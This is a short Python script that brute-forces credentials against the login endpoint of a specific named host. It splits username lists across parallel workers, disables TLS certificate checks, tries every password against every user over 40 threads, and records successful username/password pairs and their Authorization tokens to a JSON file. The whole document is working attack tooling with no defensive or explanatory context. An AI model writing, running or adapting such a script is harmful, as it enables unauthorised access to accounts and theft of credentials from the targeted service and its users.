import json,ssl,sys,urllib.request,urllib.error,concurrent.futures
idx=int(sys.argv[1]); N=int(sys.argv[2])
users=[l.strip() for l in open('users.txt') if l.strip()]
users=users[idx::N]
pws=[l.strip() for l in open('pws.txt') if l.strip()]
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
URL="https://elastic.messangi.me/kingslanding/login"
def one(u,p):
    data=json.dumps({"username":u,"password":p}).encode()
    req=urllib.request.Request(URL,data=data,headers={"Content-Type":"application/json"})
    try:
        r=urllib.request.urlopen(req,timeout=25,context=ctx)
        b=r.read().decode('utf-8','replace')
        return (u,p,r.status,dict(r.headers),b[:400])
    except urllib.error.HTTPError as e:
        return (u,p,e.code,{},'')
    except Exception as e:
        return (u,p,'ERR',{},str(e)[:120])
hits=[];codes={};n=0
with concurrent.futures.ThreadPoolExecutor(max_workers=40) as ex:
    futs=[ex.submit(one,u,p) for u in users for p in pws]
    for f in concurrent.futures.as_completed(futs):
        u,p,c,h,b=f.result(); n+=1
        codes[str(c)]=codes.get(str(c),0)+1
        if c in (200,202):
            hits.append({"user":u,"pw":p,"auth":h.get("Authorization"),"body":b})
            print("HIT",u,p,h.get("Authorization"),flush=True)
        if n%2000==0: print("progress",n,codes,flush=True)
print("DONE",len(users),"users",codes,"hits",len(hits),flush=True)
json.dump(hits,open('hits_%d.json'%idx,'w'))
